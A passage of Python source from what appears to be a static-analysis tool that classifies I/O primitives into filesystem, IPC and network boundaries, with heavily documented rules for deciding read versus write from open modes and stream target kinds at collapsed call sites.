    """How many name-to-boundary assertions a run rests on, and how many of
    them the catalogue argues for (INV-nular).

    WHAT A ROW ACTUALLY ASSERTS. ``fs_read: [{module: glob, functions:
    [glob]}]`` says "the name ``glob.glob`` crosses the filesystem-read
    boundary". Nothing checks that the named primitive performs that
    operation, and rows where it did not are a known failure shape --
    in-process cells declared ``db_read``, socket setup declared
    ``net_recv``, query builders declared ``db_read``, constructors declared
    ``net_send``, path arithmetic declared ``fs_read``. The assertions are
    name-bound and unverified, so they are DISCLOSED rather than read.

    THE COUNT IS DERIVED HERE RATHER THAN WRITTEN DOWN, AND ITS UNIT IS NAMES.
    "Entry" has several defensible readings (YAML entries, ``(boundary,
    module)`` groups, ...) that give different numbers for one unchanged
    catalogue, so it is not a unit, and a written-down literal would encode
    whichever reading its author held. The name count is unambiguous and is
    recomputed on every run.

    THE UNIT IS THE ASSERTION, NOT THE PRIMITIVE. ``builtins.open`` is
    declared under ``fs_read`` and ``fs_write``; those are two claims about
    what it does, each separately wrong-able, so the key is
    ``(module, name, boundary, kind)``. Deduplication across ``languages``
    matters for the same reason it matters in ``load_catalog``: scala inherits
    java's rows, and summing per-language totals would count one assertion
    twice for a repository that happens to contain both.

    THE KEY CARRIES NO LANGUAGE. Every large cross-language overlap in the
    shipped catalogues is a DECLARED parent edge (java/kotlin/scala, c/cpp,
    elixir/erlang -- all in ``_CATALOG_PARENTS``), so collapsing it is the
    intent. The incidental collisions that remain are a handful of keys
    (``time.time``, ``time.clock_gettime`` and ``time.clock_getres`` under
    ``host_info_read`` in both c and python, ``os.getenv`` / ``os.putenv`` / ``os.unsetenv`` in erlang and
    python, ``os.type`` in elixir and javascript), and each of those really is
    the same primitive under the same boundary reached from two languages. A
    language-qualified key would fix nothing and would break the parent case
    the test suite pins.

    COMMUNITY-OVERLAY ROWS ARE COUNTED APART, ON ADR-0047's OWN REASONING.
    Ruling 6 gave them a third provenance state -- shipped by hypergumbo,
    vouched for by nobody -- because collapsing them into either neighbour
    misstates them. Most of them carry ``notes``, so folding them into
    "carries a written rationale" would offer, as evidence that a kind was
    argued for, prose attached to rows the tool declines to stand behind. They
    are reported in their own key and excluded from both shipped totals.

    ``notes`` IS A PROXY AND THE CALLER MUST SAY SO. It records that somebody
    wrote a reason down; it does NOT record that anyone adjudicated the row,
    and no per-row adjudication record exists. A row can carry notes without
    having been adjudicated, or be adjudicated without notes. Reporting the
    notes count while naming it adjudication would be the very failure this
    census discloses -- a name credited for a property nothing checked.

    Args:
        languages: the languages this run analysed. Unsupported ones (no
            catalogue file and no alias reaching one) contribute nothing and
            are absent from the reported ``languages``, so the denominator
            never counts a language that had no rows to offer.
        include_default_overlays: mirrors :func:`load_catalog`. False when the
            caller passed ``--no-default-overlays``, in which case there is no
            community layer to report.

    Returns:
        ``{"languages": [...], "names": int, "names_with_rationale": int,
        "community_overlay_names": int}``.
    """
    covered: list[str] = []
    shipped: dict[tuple[str, str, str, str], bool] = {}
    community: set[tuple[str, str, str, str]] = set()
    for lang in sorted(set(languages)):
        catalog = load_catalog(lang, include_defaults=include_default_overlays)
        if not catalog.is_supported:
            # Ask the ``is_supported`` flag, not the object: the missing-file
            # fallback is a populated-looking catalogue with zero primitives,
            # so a census that trusted the object would report the language as
            # covered (WI-gofah).
            continue
        covered.append(lang)
        for prim in catalog.primitives:
            key = (prim.module, prim.name, prim.boundary, prim.kind)
            # ``unvouched`` IS THE STAMP, NOT A THING TO RE-DERIVE. The merge
            # already records the answer per row (ADR-0047); deriving it again
            # (say, by loading each catalogue twice and set-differencing the
            # keys) would be a second home for a stamped fact, free to drift
            # the first time the merge rules change.
            if prim.unvouched:
                community.add(key)
                continue
            # ANY row arguing for the assertion counts it argued-for: the same
            # name can be reached through a parent catalogue whose row carries
            # the prose and a child row that does not.
            shipped[key] = shipped.get(key, False) or bool(prim.notes)
    # A key present in BOTH tiers is a shipped assertion, not a community one:
    # the vouched row displaces the unvouched one at merge, and counting it in
    # both buckets would inflate the community line with rows the run never
    # rested on.
    community -= set(shipped)
    return {
        "languages": covered,
        "names": len(shipped),
        "names_with_rationale": sum(1 for argued in shipped.values() if argued),
        "community_overlay_names": len(community),
    }


# ---------------------------------------------------------------------------
# Mode-argument discrimination for dual-classified primitives
# ---------------------------------------------------------------------------
#
# Some primitives are catalogued under two boundaries because the CALL decides
# which applies. ``python.yaml`` says so in prose — "Dual-classified: fs_read
# when mode is 'r'/'rb' (default), fs_write when 'w'/'a'/'x'" — but ``notes``
# is free text nothing consumes, so the rule is implemented here. Without it
# the rule fails in BOTH directions at once: ``io-boundaries`` would call
# every ``open()`` a read (missing real writes) while the taint sink
# derivation called every ``open()`` a write (flagging read-mode ``open()``
# calls as host-filesystem writes). Fixing one side alone moves the error
# instead of removing it, so the rule lives here once and both consumers
# route through it.
#
# ONLY the fs_read/fs_write pair qualifies. Other dual classifications in the
# catalogues are different shapes that a mode literal cannot settle and must
# not be swept in here: ``gen_udp.open`` is net_recv+net_send because one call
# genuinely does both; ``unistd.read`` is fs_read+ipc_recv+net_recv because
# the fd's kind is not knowable at the call site.
_MODE_DISCRIMINATED_PAIR = frozenset({"fs_read", "fs_write"})

# A mode string means "can write" if any of these appear in it. ``+`` is
# included deliberately: ``r+`` opens for update, and a security claim about
# filesystem writes cares that the handle CAN write, not that the caller
# happened to describe it as a read.
_WRITE_MODE_CHARS = frozenset("wax+")


def resolve_mode_boundary(io_mode: Optional[str]) -> str:
    """Map an ``open``-style mode string to ``fs_read`` or ``fs_write``.

    ``None`` means the mode was not a statically-readable literal — either
    absent (``open(p)``, which Python defaults to ``"r"``) or computed
    (``open(p, m)``). Both resolve to ``fs_read``: absence IS evidence
    because the language documents the default, and a computed mode is
    ignorance, which licenses nothing. Guessing ``fs_write`` from ignorance
    would re-create the false-positive population this exists to remove.
    """
    if not io_mode:
        return "fs_read"
    return (
        "fs_write"
        if _WRITE_MODE_CHARS & set(io_mode)
        else "fs_read"
    )


def resolve_mode_boundary_across_sites(
    io_modes: Optional[Sequence[Optional[str]]],
) -> str:
    """:func:`resolve_mode_boundary`, asked of EVERY collapsed call site.

    ``deduplicate_edges`` keeps one edge per
    ``(src, dst, edge_type)`` (INV-vukiv), so a function that calls ``open(p, 'r')`` at one
    line and ``open(p, 'w')`` at another arrives here as a single edge. Reading
    the singular ``io_mode`` off that edge would answer for whichever site
    happened to be encountered first, so adding ``open(p, 'r')`` above an
    ``open(p, 'w').close()`` would DELETE the real truncating write and report
    ``fs_read`` only.

    ANY WRITING SITE MAKES THE RELATIONSHIP A WRITE, and that is the reverse of
    the direction :func:`resolve_mode_boundary` argues for ABSENCE — on purpose.
    That docstring is right that guessing ``fs_write`` from ignorance (an absent
    or computed mode) would re-create the false-positive population the mode
    gate exists to remove. Sites that DISAGREE are not ignorance: ``'w'`` was
    read off the source at one of them. With positive evidence that a write
    happens somewhere in the collapsed relationship, ``fs_write`` is
    evidence-backed, while ``fs_read`` would discard a write the analyzer
    actually saw — a false negative on a security question, which is the
    trade this subsystem consistently refuses.
    """
    if not io_modes:
        return resolve_mode_boundary(None)
    return (
        "fs_write"
        if any(resolve_mode_boundary(m) == "fs_write" for m in io_modes)
        else "fs_read"
    )


def call_site_modes(
    edge_meta: Optional[Mapping[str, Any]],
) -> tuple[Optional[str], ...]:
    """Every statically-known open-mode among an edge's collapsed call sites.

    ONE READER for a two-shaped fact, so no consumer has to know that
    ``io_mode`` becomes ``io_mode_values`` the moment two collapsed sites
    disagree (``ir._absorb_call_site``, INV-vukiv). Both the boundary tagger
    and taint's sink matcher call this rather than reaching into ``meta``
    themselves — a second copy of the plural/singular fallback is exactly the
    shape that leaves one consumer reading the old key forever.

    ``None`` IS A SITE WITH NO MODE (INV-rajak): the collapse records a site
    that carried no ``io_mode`` as ``None``, and every consumer reads it as
    :func:`resolve_mode_boundary` reads a single unmoded call. Dropping it
    would let ``open(q, 'w')`` erase the ``fs_read`` of a
    ``json.load(open(p))`` beside it, confirming a ``must_not_exist: fs_read``
    claim.

    Validated rather than trusted: ``meta`` is an open dict deserialized from
    an artifact that may predate either key or have been hand-edited, so a
    non-list ``_values`` falls back to the singular and a non-string member is
    read as ``None``, a site whose mode is unknown -- never dropped, because a
    dropped site is the defect above.
    """
    return _call_site_values(edge_meta, "io_mode")


def _call_site_values(
    edge_meta: Optional[Mapping[str, Any]], key: str,
) -> tuple[Optional[str], ...]:
    """The shared body of :func:`call_site_modes` and :func:`call_site_target_kinds`."""
    meta = edge_meta or {}
    values = meta.get(f"{key}_values")
    if isinstance(values, list):
        return tuple(v if isinstance(v, str) else None for v in values)
    single = meta.get(key)
    return (single,) if isinstance(single, str) else ()


#: Target kinds at which a call site touches nothing outside this process.
#:
#: TWO DIFFERENT REASONS, ONE PREDICATE, and the name says the predicate rather
#: than either reason: "discarding" would be a WRITE-flavoured word for a set
#: that also holds a read-side kind, smuggling a second meaning under one name.
#:
#:   ``null_device``  the kernel throws the bytes away (INV-nular)
#:   ``in_memory``    the bytes never left the process to begin with: a
#:                    ``bufio.NewScanner(strings.NewReader(s))`` wraps a
#:                    buffer, not a channel (WI-lipis)
#:
#: Both make the CLAIM FALSE rather than merely unproven, which is what
#: licenses a gate on them at all.
#:
#: Deliberately ABSENT: ``std_stream`` (a write to /dev/stderr really does
#: leave the process and can publish a secret; it is a ``logging`` crossing,
#: not a filesystem one) and ``unresolved`` (``> "$OUT"`` is a real write to a
#: place we cannot name).
_NON_CROSSING_TARGET_KINDS: Final[frozenset[str]] = frozenset({
    "null_device", "in_memory",
})


#: For a call site that READS, the boundary each target kind actually crosses.
#:
#: DIRECTION IS THE ASKER'S, NOT THE MAP'S, and that is why this is not simply
#: ``TARGET_KIND_BOUNDARY``. A ``host_path`` WRITE is ``fs_write`` and a
#: ``host_path`` READ is ``fs_read``; the target kind alone does not decide, so
#: a single direction-free map would carry two facts under one name -- the
#: shape behind INV-tutar. The consumer is the SOURCE side, which is a read by
#: construction, and the name says so.
#:
#: The non-crossing kinds are deliberately ABSENT here and answered from
#: :data:`_NON_CROSSING_TARGET_KINDS` at call time rather than copied in: two
#: homes for one vocabulary is exactly what
#: ``test_widening_the_vocabulary_moves_the_source_side_too`` exists to catch,
#: and an import-time copy would make that gate pass while the fact drifted.
_READ_TARGET_KIND_BOUNDARY: Final[Mapping[str, str]] = {
    # A ``bufio.New*`` site commonly wraps an ``os.Open`` handle. That read
    # really does cross a boundary -- it is just ``fs_read``, which is absent
    # from ``AUTO_SOURCE_LABEL_MAP`` by design, because the sensitivity of a
    # file read depends on what is stored (WI-lipis).
    "host_path": "fs_read",
    "std_stream": "ipc_recv",
    # ``pipe`` and ``net_stream`` are here because the write side has them
    # and the key vocabulary is ONE set (pinned by
    # ``test_the_two_maps_share_one_key_vocabulary``; WI-suhug). A ``pipe`` is a channel
    # whose far end is another process (``cmd.StdoutPipe()``, ``os.Pipe()``);
    # a ``net_stream`` is a connection or a response writer -- the kind that
    # lets a network stream select go's ``net_recv`` rows (INV-bagok).
    "pipe": "ipc_recv",
    "net_stream": "net_recv",
    # ``unresolved`` is deliberately absent: a variable target is a real read
    # to a place we cannot name, so the catalogue's own row must decide.
}

#: For a call site that WRITES, the boundary each target kind actually crosses.
#:
#: The twin of :data:`_READ_TARGET_KIND_BOUNDARY`, and the reason that map is
#: not simply ``TARGET_KIND_BOUNDARY``: ``host_path`` is ``fs_write`` here and
#: ``fs_read`` there, ``std_stream`` is ``logging`` here (WI-dutah, for
#: c / rust / js / elixir: terminal output is not IPC) and ``ipc_recv``
#: there. Writers such
#: as ``io.WriteString`` / ``fmt.Fprint*`` take any ``io.Writer`` as their
#: first argument, so ONE fixed boundary misreports, e.g., a plaintext written
#: to a child's ``StdinPipe`` as a host-filesystem crossing (WI-suhug).
#:
#: The non-crossing kinds are answered from :data:`_NON_CROSSING_TARGET_KINDS`
#: at call time, exactly as the read map does and for the same reason.
_WRITE_TARGET_KIND_BOUNDARY: Final[Mapping[str, str]] = {
    "host_path": "fs_write",
    "std_stream": "logging",
    "pipe": "ipc_send",
    "net_stream": "net_send",
}

#: Direction -> the map that answers it. The two functions below and every
#: resolver take the direction from HERE, so a third direction (or a renamed
#: map) has one place to land. The name carries neither ``BOUNDAR`` nor
#: ``KIND`` on purpose: both axis-drift scanners select dict literals by name
#: filter and would read the direction keys as off-axis values.
_TARGET_MAP_BY_DIRECTION: Final[Mapping[str, Mapping[str, str]]] = {
    "read": _READ_TARGET_KIND_BOUNDARY,
    "write": _WRITE_TARGET_KIND_BOUNDARY,
}


def _boundary_for_target_kind(
    kind: Optional[str], direction: str,
) -> tuple[bool, Optional[str]]:
    """``(known, boundary)`` for a call in ``direction`` at ``kind``.

    ``known=False`` means this vocabulary has no opinion and the caller must
    fall back to the catalogue row -- the only safe default in a direction that
    removes findings. ``known=True, boundary=None`` means the call crosses
    nothing at all. ``kind=None`` is a collapsed site the analyzer did not
    stamp (INV-rajak), and the vocabulary has no opinion on it.
    """
    if kind is None:
        return False, None
    if kind in _NON_CROSSING_TARGET_KINDS:
        return True, None
    table = _TARGET_MAP_BY_DIRECTION[direction]
    if kind in table:
        return True, table[kind]
    return False, None


def read_boundary_for_target_kind(kind: Optional[str]) -> tuple[bool, Optional[str]]:
    """``(known, boundary)`` for a READ at ``kind``; see :func:`_boundary_for_target_kind`."""
    return _boundary_for_target_kind(kind, "read")


def call_site_unfollowed_constructs(
    edge_meta: Optional[Mapping[str, Any]],
) -> tuple[Optional[str], ...]:
    """Every ``unfollowed_construct`` stamp among an edge's collapsed call
    sites (INV-nohob), read the one way :func:`call_site_modes` reads
    ``io_mode``. ``None`` is a site with no stamp."""
    return _call_site_values(edge_meta, "unfollowed_construct")


def call_site_target_kinds(
    edge_meta: Optional[Mapping[str, Any]],
) -> tuple[Optional[str], ...]:
    """Every ``io_target_kind`` among an edge's collapsed call sites.

    The ``io_target_kind`` sibling of :func:`call_site_modes`, and it exists for
    the same reason: the call-site collapse (INV-vukiv) turns the singular
    key into ``io_target_kind_values`` the moment two sites disagree, and a consumer that
    only knew the singular spelling would read one site's answer as the
    relationship's. One reader, so no consumer has to know that.

    ``None`` is a site the analyzer did not stamp (INV-rajak), and it is what
    keeps one ``in_memory`` scanner from reading as the whole edge: no
    consumer's vocabulary knows ``None``, so each abstains exactly as it does
    for a single unstamped call.
    """
    return _call_site_values(edge_meta, "io_target_kind")


def call_site_argument_counts(
    edge_meta: Optional[Mapping[str, Any]],
) -> tuple[Optional[int], ...]:
    """How many arguments each of an edge's collapsed call sites writes.

    ``argument_count`` when the sites agree, ``argument_count_values`` when
    they do not; ``None`` there is a site that states no count. Empty when
    the edge states none at all.
    """
    meta = edge_meta or {}
    values = meta.get("argument_count_values")
    if isinstance(values, list):
        return tuple(
            v if isinstance(v, int) and not isinstance(v, bool) else None for v in values)
    single = meta.get("argument_count")
    return (single,) if isinstance(single, int) and not isinstance(single, bool) else ()


def _narrow_by_argument_count(
    hits: Sequence[IoPrimitive], argument_counts: Optional[Sequence[Optional[int]]],
) -> list[IoPrimitive]:
    """Drop each row that requires an argument count no call site states
    (``IoPrimitive.requires_argument_count``). A row that requires none is
    kept whatever the sites say."""
    stated = set(argument_counts or ())
    return [
        h for h in hits
        if h.requires_argument_count is None or stated.intersection(h.requires_argument_count)
    ]


def call_site_attr_carriers(
    edge_meta: Optional[Mapping[str, Any]],
) -> tuple[Optional[str], ...]:
    """Every ``attr_carrier`` among an attribute edge's collapsed uses (INV-hopib).

    The third reader of this shape, beside :func:`call_site_modes` and
    :func:`call_site_target_kinds`: a stream used through ``print`` on one line
    and through ``json.dump`` on the next collapses to one edge carrying
    ``attr_carrier_values``, and ``None`` there is a use outside any call. A
    consumer reading only the singular key would take one use's carrier for the
    whole relationship -- and drop a stream that is still written elsewhere.
    """
    return _call_site_values(edge_meta, "attr_carrier")


def target_kinds_cross_no_boundary(target_kinds: Sequence[Optional[str]]) -> bool:
    """True when EVERY collapsed call site discards what it is handed.

    The direction needs defending because refusing to classify is normally
    the wrong answer in this module (INV-nular). Without it, a script whose
    only redirect is ``echo "$API_KEY" > /dev/null`` returns ``violated``
    (rc 1) against ``{boundary: fs_write, must_not_exist: true}``. Nothing is
    written to any filesystem: the kernel
    discards the bytes and no observation anywhere differs because the redirect
    ran. The claim being refused is FALSE, not merely unproven — which is what
    separates this from ``> "$OUT"``, where "wrote somewhere I cannot name" is
    a real write and stays classified.

    EVERY site, not any. One real target among the collapsed sites and the edge
    classifies normally: silencing a real write on the strength of a
    DIFFERENT call site is the false-negative trade that the conservative
    merge (INV-fubag) and the collapse rule (INV-vukiv) both exist to refuse.

    An edge with no ``io_target_kind`` at all — every non-bash edge, and any
    bash edge from a map written before the key existed — returns False and
    is classified normally.
    """
    return bool(target_kinds) and all(
        kind in _NON_CROSSING_TARGET_KINDS for kind in target_kinds
    )


def _mode_discriminated_keys(
    primitives: Iterable[IoPrimitive],
) -> frozenset[tuple[str, str, str]]:
    """THE rule, over whatever population the caller holds.

    Two callers ask this of different populations on purpose:
    :func:`mode_discriminated_primitives` asks it of a whole catalogue (to
    decide which derived sinks are mode-gated), and :func:`_narrow_by_mode`
    asks it of one short-name bucket (to decide which rows a call's mode
    eliminates). Sharing the ITERATION would be wrong; sharing the RULE is the
    point — a second copy of "same primitive, both fs boundaries, not
    simultaneous" is what drifts.
    """
    by_primitive: dict[tuple[str, str, str], set[str]] = {}
    simultaneous: set[tuple[str, str, str]] = set()
    for p in primitives:
        key = (p.module, p.name, p.kind)
        by_primitive.setdefault(key, set()).add(p.boundary)
        if p.simultaneous:
            simultaneous.add(key)
    return frozenset(
        key
        for key, boundaries in by_primitive.items()
        if _MODE_DISCRIMINATED_PAIR <= boundaries and key not in simultaneous
    )


def _narrow_by_mode(
    hits: Sequence[IoPrimitive], io_modes: Optional[Sequence[Optional[str]]],
) -> list[IoPrimitive]:
    """Drop the losing row of every mode-discriminated primitive in ``hits``.

    Everything else passes through untouched, which is the whole point: a
    short-name bucket routinely holds unrelated primitives (``unistd.read`` is
    fs_read, ipc_recv AND net_recv because the fd's kind is not knowable here),
    and a mode literal settles none of them. Only a primitive declared under
    BOTH fs boundaries under its OWN ``(module, name, kind)`` is narrowed.
    """
    gated = _mode_discriminated_keys(hits)
    if not gated:
        return list(hits)
    wanted = resolve_mode_boundary_across_sites(io_modes)
    return [
        h for h in hits
        if (h.module, h.name, h.kind) not in gated or h.boundary == wanted
    ]


#: The boundaries the READ target-kind vocabulary can produce.
#:
#: DERIVED from :data:`_READ_TARGET_KIND_BOUNDARY` rather than listed, because a
#: listed copy is the "one fact, two homes" shape: widening the vocabulary at its single home must move the
#: discrimination rule with it, and an import-time copy would let the two drift
#: while every test still passed.
_READ_BOUNDARY_VALUES: Final[frozenset[str]] = frozenset(
    _READ_TARGET_KIND_BOUNDARY.values()
)
_WRITE_BOUNDARY_VALUES: Final[frozenset[str]] = frozenset(
    _WRITE_TARGET_KIND_BOUNDARY.values()
)
_GATING_VALUES_BY_DIRECTION: Final[Mapping[str, frozenset[str]]] = {
    "read": _READ_BOUNDARY_VALUES,
    "write": _WRITE_BOUNDARY_VALUES,
}


def resolve_target_kind_across_sites(
    target_kinds: Optional[Sequence[Optional[str]]],
    *,
    direction: str = "read",
) -> Optional[str]:
    """The boundary EVERY collapsed call site agrees on, or ``None``.

    ``direction`` is the ASKER'S: a source reads, a sink writes, and a
    catalogue row is narrowed in the direction its own boundaries name
    (:func:`_target_kind_gated_directions`). The default is ``read``, the
    direction of callers that pass none.

    ALL, NOT ANY, AND THE QUANTIFIER IS THE DESIGN. Its sibling
    :func:`resolve_mode_boundary_across_sites` picks ``fs_write`` when ANY site
    writes, because that seam keeps a finding that a read above it would
    delete. This seam runs in the opposite direction: ``c.yaml`` and
    ``haskell.yaml`` file their stream-takers as ``fs_read``, which mints no
    taint source, so selecting ``ipc_recv`` ADDS findings. Choosing it on the
    strength of ONE site among several would reclassify a file read as an IPC
    receive -- the false positive the ``fs_read`` default exists to avoid.

    ``None`` means "abstain: keep the catalogue's own row selection", and it
    is returned for three different reasons, all of which are abstentions
    rather than answers:

    * no site carries a kind -- e.g. any edge written before the key existed;
    * some site's kind is one this vocabulary has no opinion on
      (``unresolved``, or a value a future analyzer stamps);
    * some site crosses NOTHING (``in_memory``). That is a real fact, but it is
      :func:`_source_call_can_mint_taint`'s to act on, not a boundary to
      select. Answering it here would give the row a second home.
    """
    if not target_kinds:
        return None
    wanted: Optional[str] = None
    for kind in target_kinds:
        known, boundary = _boundary_for_target_kind(kind, direction)
        if not known or boundary is None:
            return None
        if wanted is None:
            wanted = boundary
        elif wanted != boundary:
            return None
    return wanted


def _target_kind_gated_directions(
    primitives: Iterable[IoPrimitive],
) -> dict[tuple[str, str, str], str]:
    """Each primitive whose boundary a STREAM ARGUMENT decides, with its direction.

    THE RULE IS "TWO OR MORE BOUNDARIES OF ONE DIRECTION", and it earns its
    shape by what it EXCLUDES rather than by what it admits:

    * ``builtins.open`` is ``fs_read`` + ``fs_write``: ONE of each direction,
      so neither intersection reaches two and this seam never touches it --
      the mode seam keeps it (INV-rusof). That exclusion is a
      consequence of the rule, not a second clause bolted on, which is why
      there is no reference to ``_mode_discriminated_keys`` here.
    * ``simultaneous`` primitives are excluded (INV-zumin): both
      rows are true AT ONCE, so there is nothing to discriminate and dropping
      one would lose a real crossing.
    * a primitive with two or more boundaries in BOTH directions is REFUSED,
      not guessed: one stamp cannot say which direction it names. ``io.Copy``
      rowed as fs_read+ipc_recv and fs_write+ipc_send is the shape, and it is
      deferred on its row until the mode seam can say which end a site is.
      The loader calls this so the refusal surfaces at load, never at match.

    ``c.stdio.fgets`` (fs_read + ipc_recv), ``c.unistd.read`` (three read
    boundaries), go's ``bufio`` family, and go's ``io.WriteString`` /
    ``fmt.Fprint*``, c's ``unistd.write`` and haskell's ``hPut*`` (two or more
    WRITE boundaries, WI-suhug) are what it admits.
    """
    by_primitive: dict[tuple[str, str, str], set[str]] = {}
    simultaneous: set[tuple[str, str, str]] = set()
    for p in primitives:
        key = (p.module, p.name, p.kind)
        by_primitive.setdefault(key, set()).add(p.boundary)
        if p.simultaneous:
            simultaneous.add(key)
    gated: dict[tuple[str, str, str], str] = {}
    for key, boundaries in by_primitive.items():
        if key in simultaneous:
            continue
        directions = [
            direction
            for direction, values in _GATING_VALUES_BY_DIRECTION.items()
            if len(boundaries & values) >= 2
        ]
        if len(directions) > 1:
            module, name, _kind = key
            raise ValueError(
                f"{module}.{name} is declared under two or more boundaries "
                f"in both the read and the write direction "
                f"({sorted(boundaries)}); one io_target_kind stamp cannot "
                f"say which direction a site is. Split it into two "
                f"primitives, declare it simultaneous, or leave it at one "
                f"boundary per direction until the mode seam can tell."
            )
        if directions:
            gated[key] = directions[0]
    return gated


def _check_required_target_kind(
    language: str, module: str, boundary: str, kind: str,
) -> None:
    """Refuse a ``requires_target_kind`` that could never select its own row."""
    for direction, values in _GATING_VALUES_BY_DIRECTION.items():
        if boundary in values:
            answer = _TARGET_MAP_BY_DIRECTION[direction].get(kind)
            if answer == boundary:
                return
            raise ValueError(
                f"{language}: {module} row under {boundary!r} declares "
                f"requires_target_kind={kind!r}, which a {direction} resolves "
                f"to {answer!r}, not to this row's boundary. Expected a kind "
                f"from {sorted(k for k, b in _TARGET_MAP_BY_DIRECTION[direction].items() if b == boundary)}."
            )
    raise ValueError(
        f"{language}: {module} row under {boundary!r} declares "
        f"requires_target_kind={kind!r}, but {boundary!r} is not a read or "
        f"write boundary a target kind can select."
    )


def _required_argument_counts(
    language: str, module: str, boundary: str, declared: Any,
) -> Optional[tuple[int, ...]]:
    """A row's ``requires_argument_count`` as a sorted tuple, or ``None``
    when the row declares none. Refuses anything but a non-negative integer
    or a non-empty list of them."""
    if declared is None:
        return None
    listed = declared if isinstance(declared, list) else [declared]
    if not listed or any(
        isinstance(n, bool) or not isinstance(n, int) or n < 0 for n in listed
    ):
        raise ValueError(
            f"Catalog for {language!r}: {boundary} row for {module!r} "
            f"has requires_argument_count={declared!r}; it must be "
            f"a non-negative integer or a list of them, the "
            f"numbers of arguments a call may write."
        )
    return tuple(sorted(set(listed)))


def _required_kind_holds(
    row: IoPrimitive, target_kinds: Optional[Sequence[Optional[str]]],
) -> bool:
    """Whether every site's stamp resolves to a ``requires_target_kind`` row."""
    direction = next(
        d for d, values in _GATING_VALUES_BY_DIRECTION.items()
        if row.boundary in values
    )
    return bool(
        resolve_target_kind_across_sites(target_kinds, direction=direction)
        == row.boundary
    )


def _target_kind_discriminated_keys(
    primitives: Iterable[IoPrimitive],
) -> frozenset[tuple[str, str, str]]:
    """The keys of :func:`_target_kind_gated_directions`, for callers that
    only need membership (the taint derivation)."""
    return frozenset(_target_kind_gated_directions(primitives))


def _narrow_by_target_kind(
    hits: Sequence[IoPrimitive], target_kinds: Optional[Sequence[Optional[str]]],
) -> list[IoPrimitive]:
    """Drop the losing rows of every target-kind-discriminated primitive.

    NARROWING RATHER THAN SELECTING, ON EVERY PATH, and that is a design choice
    rather than an accident of where it was wired. The mode seam has both a
    ``select_`` and a ``_narrow_`` form because only its gate path needs the
    list; this one is narrowing everywhere because it has to COMPOSE with the
    mode seam — ``select_by_mode(_narrow_by_target_kind(...))`` still lets a
    mode settle whatever the stream argument did not, whereas two selectors in
    a row would have the first one decide what the second exists to decide.
    There is deliberately no selecting twin: nothing could call it without
    breaking that composition (WI-famig).

    :func:`gate_named_entry` needs the whole bucket for the same reason, since
    it applies its own kind and ambiguity rules to it.

    WHAT AN ABSTENTION LEAVES BEHIND IS THE SAFETY ARGUMENT. Returning the list
    untouched means the downstream selection falls back to the FIRST-DECLARED
    row, and ``c.yaml`` / ``haskell.yaml`` declare ``fs_read`` first on purpose:
    a call whose stream origin cannot be recovered classifies as the
    ``fs_read`` row. Declaration order is therefore load-bearing and is
    pinned by a test against the shipped catalogues.

    THIS ARM IS NOT OPTIONAL. C's ``fgets`` carries no module slot, so it
    reaches ``lookup_with_module``'s short-name fallback and never touches the
    two arms that call :func:`select_by_mode`. As with the mode seam, a
    predicate is inert until every call site passes it, so that arm narrows
    too.
    """
    # A row that requires a stamp is dropped without one -- there is no
    # abstention to fall back to (``IoPrimitive.requires_target_kind``,
    # WI-dorus).
    hits = [
        h for h in hits
        if h.requires_target_kind is None or _required_kind_holds(h, target_kinds)
    ]
    gated = _target_kind_gated_directions(hits)
    if not gated:
        return list(hits)
    wanted_by_direction = {
        direction: resolve_target_kind_across_sites(
            target_kinds, direction=direction,
        )
        for direction in set(gated.values())
    }
    kept: list[IoPrimitive] = []
    for h in hits:
        direction = gated.get((h.module, h.name, h.kind))
        if direction is None:
            kept.append(h)
            continue
        wanted = wanted_by_direction[direction]
        if wanted is None or h.boundary == wanted:
            kept.append(h)
    return kept


def boundaries_of(meta: "Mapping[str, Any] | None") -> list[str]:
    """Every boundary an edge's classification says it reaches (WI-votat).

    ``io_boundaries`` when the call is true for more than one (a
    ``simultaneous`` row, or a collapsed edge whose sites span modes); it
    always contains the scalar. Else the scalar ``io_boundary``, which alone
    names only the FIRST declared row (first-declared-wins). A consumer that
    asks "does this edge reach boundary B" reads this, never the scalar:
    reading the scalar, ``slice --io-boundary subprocess`` would drop every
    ``ipc_recv`` + ``subprocess`` launch (``subprocess.check_output``,
    ``execSync``) that ``io-boundaries`` lists under both.
    """
    if not meta:
        return []
    many = meta.get("io_boundaries")
    if many:
        return list(many)
    one = meta.get("io_boundary")
    return [one] if one else []


def mode_spanned_boundaries(
    catalog: "IoBoundaryCatalog",
    match: IoPrimitive,
    io_modes: Sequence[Optional[str]],
) -> frozenset[str]:
    """Both fs boundaries when ONE edge's collapsed sites span read AND write.

    :func:`resolve_mode_boundary_across_sites` picks ``fs_write`` for a
    relationship that writes at some site (INV-vukiv), which stops a real truncating
    ``open(p, 'w')`` from being deleted by a read above it — but on its own
    that just trades the lost write for a lost READ, fixing one false negative
    by making another.

    Both crossings are TRUE, so both are reported. That is what
    ``io_boundaries`` (plural) is for and what ``compute_boundary_map``
    fans out over: it exists because several facts about one call can hold at
    once and a single slot resolved last-writer-wins loses all but one
    (INV-zumin).
    A collapsed multi-site edge is the same shape arriving by a different road —
    there, the several facts belong to several CALL SITES rather than to several
    catalogue rows.

    Narrow on purpose. Only a primitive its own catalogue declares under BOTH fs
    boundaries can be spanned (``unistd.read`` is fs_read, ipc_recv and net_recv
    because the fd's kind is unknowable, and no mode settles that), and only when
    the sites actually reach different boundaries — two ``'w'`` sites span
    nothing.
    """
    if len(io_modes) < 2:
        return frozenset()
    key = (match.module, match.name, match.kind)
    if key not in mode_discriminated_primitives(catalog):
        return frozenset()
    reached = {resolve_mode_boundary(m) for m in io_modes}
    return frozenset(reached) if len(reached) > 1 else frozenset()


def mode_discriminated_primitives(
    catalog: IoBoundaryCatalog,
) -> frozenset[tuple[str, str, str]]:
    """``(module, name, kind)`` triples whose boundary a mode literal decides.

    THE KEY IS THE PRIMITIVE, NOT THE SHORT NAME, and that distinction is
    load-bearing rather than pedantic. Rust declares ``std::fs::File.open`` as
    fs_read and ``std::fs::OpenOptions.open`` as fs_write — two different
    primitives that happen to share a short name, which is the collision
    :meth:`IoBoundaryCatalog.lookup_with_module` exists to keep apart. Keyed on
    ``name`` alone they look exactly like ``builtins.open``'s genuine dual
    classification, and the sink derivation would then gate
    ``OpenOptions.open`` on a mode no Rust analyzer stamps — deleting the sink
    outright (INV-kaduh).

    ``simultaneous`` rows are excluded for the same reason in the other
    direction. ``filelib:ensure_dir/1`` stats the path AND creates the missing
    parents: both boundaries are true at once and its signature has no mode
    argument at all, so there is nothing for a mode literal to settle.
    :attr:`IoPrimitive.simultaneous` is the declared marker for that shape, and
    consulting it here is what keeps the three multi-boundary reasons its
